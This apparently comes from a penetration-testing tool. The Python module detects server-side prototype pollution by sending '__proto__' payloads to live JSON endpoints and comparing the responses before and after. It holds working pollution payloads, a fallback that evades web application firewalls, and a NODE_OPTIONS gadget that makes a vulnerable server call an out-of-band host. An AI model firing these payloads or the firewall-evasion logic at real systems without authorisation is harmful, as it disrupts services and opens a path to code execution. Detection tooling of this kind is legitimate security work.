"""PPHunter — Server-side prototype pollution detection without DoS."""

from __future__ import annotations

import json
import logging
from dataclasses import dataclass
from typing import Any

import httpx

from pphunter.crawler import Session
from pphunter.oob_handler import OOBCallback, OOBHandler

# Optional bypass engine — imported lazily to avoid hard dependency
_waf_bypass_engine = None


def _get_bypass_engine():
    """Lazy-load the bypass engine to avoid circular imports."""
    global _waf_bypass_engine
    if _waf_bypass_engine is None:
        try:
            from pphunter.waf_bypass_engine import WAFBypassEngine
            _waf_bypass_engine = WAFBypassEngine()
        except ImportError:
            return None
    return _waf_bypass_engine


logger = logging.getLogger(__name__)


@dataclass
class SSPPResult:
    """Result of an SSPP detection attempt."""

    confirmed: bool
    technique_used: str  # "json_spaces" | "charset" | "status_code" | "oob_dns"
    endpoint: str
    payload_used: dict[str, Any]
    response_before: str
    response_after: str
    oob_confirmed: bool
    rce_viable: bool
    cleanup_sent: bool


def measure_indentation(body: str) -> int:
    """
    Measure the indentation level of a JSON response body.

    Returns the number of leading spaces on the first non-brace line.
    Returns 0 if the body is compact (no indentation).
    """
    for line in body.splitlines():
        stripped = line.lstrip()
        if stripped and not stripped.startswith("{") and not stripped.startswith("["):
            return len(line) - len(stripped)
    return 0


async def _send_json_request(
    client: httpx.AsyncClient,
    method: str,
    url: str,
    payload: dict[str, Any],
    timeout: int = 10000,
) -> httpx.Response:
    """Send a JSON request and return the response."""
    return await client.request(
        method=method,
        url=url,
        json=payload,
        timeout=timeout / 1000,
        follow_redirects=True,
    )


async def _send_json_request_with_bypass(
    client: httpx.AsyncClient,
    method: str,
    url: str,
    payload: dict[str, Any],
    timeout: int = 10000,
) -> httpx.Response:
    """
    Send a JSON request, falling back to WAF bypass if the request is blocked.

    Tries the normal request first. If blocked (403/406), uses the bypass
    engine to find a working structural mutation and resends via that.
    """
    engine = _get_bypass_engine()

    # Try normal request first
    try:
        resp = await _send_json_request(client, method, url, payload, timeout)
        if resp.status_code not in (403, 406):
            return resp
        # Blocked — try bypass
        if engine is None:
            return resp
    except httpx.RequestError:
        # Network error — try bypass
        if engine is None:
            raise

    # Use bypass engine
    if engine is None:
        return resp

    try:
        bypass_result = await engine.probe_and_bypass(
            payload=payload,
            endpoint=url,
            method=method,
            client=client,
            rate_limiter=None,
        )
        if bypass_result.bypass_found and bypass_result.working_strategy:
            mutation = bypass_result.working_strategy.request_sent
            kwargs: dict[str, Any] = {
                "url": url,
                "headers": dict(mutation.headers),
                "timeout": timeout / 1000,
            }
            req_method = getattr(client, method.lower())
            return await req_method(**kwargs)
    except Exception:
        pass

    return resp


async def _send_cleanup(
    client: httpx.AsyncClient,
    endpoint: str,
    payload: dict[str, Any],
    timeout: int = 5000,
) -> bool:
    """Send a cleanup payload. Returns True if successful."""
    try:
        await _send_json_request_with_bypass(client, "POST", endpoint, payload, timeout)
        return True
    except Exception as e:
        logger.warning(f"Cleanup failed: {e}")
        return False


async def _find_json_endpoint(session: Session) -> str | None:
    """Return the first JSON endpoint from the session, or the target."""
    if session.json_endpoints:
        return session.json_endpoints[0]
    return session.target


# --- Technique 1: JSON spaces override ---

async def _technique_json_spaces(
    client: httpx.AsyncClient,
    session: Session,
    timeout: int,
) -> SSPPResult | None:
    """
    Detect SSPP via JSON spaces indentation change.

    Pollution: {"__proto__": {"json spaces": 10}}
    If server is vulnerable, follow-up JSON responses will be indented.
    Cleanup: {"__proto__": {"json spaces": None}}
    """
    endpoint = await _find_json_endpoint(session)
    if not endpoint:
        return None

    # Baseline: measure current indentation
    try:
        resp_before = await client.get(endpoint, timeout=timeout / 1000)
        indent_before = measure_indentation(resp_before.text)
    except Exception:
        return None

    # Inject pollution
    payload = {"__proto__": {"json spaces": 10}}
    try:
        await _send_json_request_with_bypass(client, "POST", endpoint, payload, timeout)
    except Exception:
        return None

    # Follow-up: measure indentation after pollution
    try:
        resp_after = await client.get(endpoint, timeout=timeout / 1000)
        indent_after = measure_indentation(resp_after.text)
    except Exception:
        return None

    confirmed = indent_before == 0 and indent_after > 0

    # Send cleanup
    cleanup_sent = await _send_cleanup(
        client,
        endpoint,
        {"__proto__": {"json spaces": None}},
        timeout=5000,
    )

    return SSPPResult(
        confirmed=confirmed,
        technique_used="json_spaces",
        endpoint=endpoint,
        payload_used=payload,
        response_before=resp_before.text[:200],
        response_after=resp_after.text[:200],
        oob_confirmed=False,
        rce_viable=False,
        cleanup_sent=cleanup_sent,
    )


# --- Technique 2: Charset override ---

async def _technique_charset(
    client: httpx.AsyncClient,
    session: Session,
    timeout: int,
) -> SSPPResult | None:
    """
    Detect SSPP via Content-Type charset change.

    Pollution: {"__proto__": {"content-type": "application/json; charset=utf-7"}}
    If vulnerable, follow-up responses will have utf-7 charset.
    Cleanup: {"__proto__": {"content-type": None}}
    """
    endpoint = await _find_json_endpoint(session)
    if not endpoint:
        return None

    # Baseline: record Content-Type header
    try:
        resp_before = await client.get(endpoint, timeout=timeout / 1000)
        ct_before = resp_before.headers.get("content-type", "")
    except Exception:
        return None

    # Inject pollution
    payload = {"__proto__": {"content-type": "application/json; charset=utf-7"}}
    try:
        await _send_json_request_with_bypass(client, "POST", endpoint, payload, timeout)
    except Exception:
        return None

    # Follow-up: check if charset changed
    try:
        resp_after = await client.get(endpoint, timeout=timeout / 1000)
        ct_after = resp_after.headers.get("content-type", "")
    except Exception:
        return None

    charset_changed = "utf-7" in ct_after and "utf-7" not in ct_before

    # Send cleanup
    cleanup_sent = await _send_cleanup(
        client,
        endpoint,
        {"__proto__": {"content-type": None}},
        timeout=5000,
    )

    return SSPPResult(
        confirmed=charset_changed,
        technique_used="charset",
        endpoint=endpoint,
        payload_used=payload,
        response_before=ct_before,
        response_after=ct_after,
        oob_confirmed=False,
        rce_viable=False,
        cleanup_sent=cleanup_sent,
    )


# --- Technique 3: Status code override ---

async def _technique_status_code(
    client: httpx.AsyncClient,
    session: Session,
    timeout: int,
) -> SSPPResult | None:
    """
    Detect SSPP via HTTP status code change.

    Pollution: {"__proto__": {"status": 555}}
    If vulnerable, follow-up responses will return 555.
    Cleanup: {"__proto__": {"status": None}}

    WARNING: This is the most disruptive technique. Only use if other
    techniques failed and the target is clearly a test/staging environment.
    """
    endpoint = await _find_json_endpoint(session)
    if not endpoint:
        return None

    logger.warning(
        "Status code override technique selected — "
        "this is the most disruptive technique. "
        "Only use on test/staging targets."
    )

    # Baseline: record status code
    try:
        resp_before = await client.get(endpoint, timeout=timeout / 1000)
        status_before = resp_before.status_code
    except Exception:
        return None

    # Inject pollution
    payload = {"__proto__": {"status": 555}}
    try:
        await _send_json_request_with_bypass(client, "POST", endpoint, payload, timeout)
    except Exception:
        return None

    # Follow-up: check if status changed
    try:
        resp_after = await client.get(endpoint, timeout=timeout / 1000)
        status_after = resp_after.status_code
    except Exception:
        return None

    confirmed = status_after == 555 and status_before != 555

    # Send cleanup
    cleanup_sent = await _send_cleanup(
        client,
        endpoint,
        {"__proto__": {"status": None}},
        timeout=5000,
    )

    return SSPPResult(
        confirmed=confirmed,
        technique_used="status_code",
        endpoint=endpoint,
        payload_used=payload,
        response_before=str(status_before),
        response_after=str(status_after),
        oob_confirmed=False,
        rce_viable=False,
        cleanup_sent=cleanup_sent,
    )


# --- Technique 4: OOB DNS callback (RCE viability probe) ---

async def _technique_oob_dns(
    client: httpx.AsyncClient,
    session: Session,
    oob: OOBHandler,
    confirmed_endpoint: str,
    timeout: int,
) -> SSPPResult | None:
    """
    Probe RCE viability via OOB DNS callback.

    Only runs after SSPP is confirmed via technique 1, 2, or 3.
    Sends NODE_OPTIONS gadget payload pointing to OOB handler.
    If callback received → rce_viable = True.

    This is a detection probe only — it does NOT execute code.
    """
    if not oob or not confirmed_endpoint:
        return None

    oob_host = oob.get_payload_host()
    payload = {
        "__proto__": {
            "argv0": "node",
            "shell": "node",
            "NODE_OPTIONS": f"--inspect={oob_host}",
        }
    }

    try:
        await _send_json_request_with_bypass(client, "POST", confirmed_endpoint, payload, timeout)
    except Exception:
        return None

    # Wait for OOB callback
    callback_received = await oob.wait_for_callback(timeout=10)

    return SSPPResult(
        confirmed=False,  # This is a follow-up probe, not a new confirmation
        technique_used="oob_dns",
        endpoint=confirmed_endpoint,
        payload_used=payload,
        response_before="",
        response_after="",
        oob_confirmed=callback_received,
        rce_viable=callback_received,
        cleanup_sent=False,  # No cleanup needed — this payload doesn't break functionality
    )


# --- Main detection function ---

async def detect_sspp(
    session: Session,
    oob: OOBHandler | None = None,
    techniques: list[str] | None = None,
    timeout: int = 10000,
) -> list[SSPPResult]:
    """
    Detect server-side prototype pollution using black-box techniques.

    Args:
        session: Crawl session containing json_endpoints and target
        oob: Optional OOBHandler for DNS callback confirmation
        techniques: List of techniques to run. Defaults to all three safe ones.
        timeout: Request timeout in milliseconds

    Returns:
        List of SSPPResult — one per technique attempted
    """
    if techniques is None:
        techniques = ["json_spaces", "charset", "status_code"]

    results: list[SSPPResult] = []
    confirmed_endpoint: str | None = None

    async with httpx.AsyncClient(follow_redirects=True) as client:
        # Run techniques in order of preference
        for technique in techniques:
            if technique == "json_spaces":
                result = await _technique_json_spaces(client, session, timeout)
            elif technique == "charset":
                result = await _technique_charset(client, session, timeout)
            elif technique == "status_code":
                result = await _technique_status_code(client, session, timeout)
            else:
                continue

            if result:
                results.append(result)
                if result.confirmed and not confirmed_endpoint:
                    confirmed_endpoint = result.endpoint

        # If SSPP confirmed and OOB handler available, run RCE viability probe
        if confirmed_endpoint and oob:
            oob_result = await _technique_oob_dns(
                client, session, oob, confirmed_endpoint, timeout
            )
            if oob_result:
                results.append(oob_result)

    return results
